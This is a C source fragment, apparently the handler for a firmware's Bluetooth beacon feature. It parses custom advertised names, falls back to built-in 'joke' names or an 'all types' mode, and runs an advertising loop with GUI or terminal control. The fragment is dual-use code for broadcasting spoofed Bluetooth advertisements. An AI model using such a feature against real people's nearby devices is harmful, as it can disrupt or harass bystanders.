            beacon.type = BLUETOOTH_BEACON_CUSTOM; /* bare names: advertise them */
        }
        for (int i = first_name; i < provided && beacon.name_count < BLUETOOTH_BEACON_MAX; ++i) {
            const char *name = ap_get_arg_at_index(parser, i);
            if (name != NULL && name[0] != '\0') beacon.names[beacon.name_count++] = name;
        }
        if (beacon.type == BLUETOOTH_BEACON_CUSTOM && beacon.name_count == 0) {
            size_t jokes = sizeof(BLUETOOTH_BEACON_JOKE_NAMES) / sizeof(BLUETOOTH_BEACON_JOKE_NAMES[0]);
            for (size_t j = 0; j < jokes && beacon.name_count < BLUETOOTH_BEACON_MAX; ++j) {
                beacon.names[beacon.name_count++] = BLUETOOTH_BEACON_JOKE_NAMES[j];
            }
        }
    } else if (gui) {
        if (!bluetooth_beacon__pick_type(&beacon, name_buffer, sizeof(name_buffer))) return 0;
    } else {
        beacon.type = BLUETOOTH_BEACON_ALL;
    }

    /* Advertise the first device up front so a stack that can't advertise is
     * reported now, rather than silently looping over failed rounds. */
    bruce_result_t first = bluetooth_beacon__round(&beacon);
    if (first != BRUCE_OK) {
        if (gui) {
            (void)dialog__message(BRUCE_DIALOG_ERROR, "Bluetooth beacon", "Could not start advertising.");
        } else {
            stdio__printf("bluetooth beacon: could not start advertising (%d)\n", (int)first);
        }
        return -1;
    }
    /* Controller is up now, so the TX-power request can take effect. */
    (void)bluetooth__set_adv_tx_power(beacon.tx_power);
    (void)status_icon__push_named(BLUETOOTH_BEACON_STATUS_ICON_KEY, "bluetooth");

    if (gui) bluetooth_beacon__gui(&beacon, name_buffer, sizeof(name_buffer));
    else bluetooth_beacon__tty(&beacon);

    (void)bluetooth__advertise_stop();
    (void)status_icon__remove(BLUETOOTH_BEACON_STATUS_ICON_KEY);
    return 0;
}
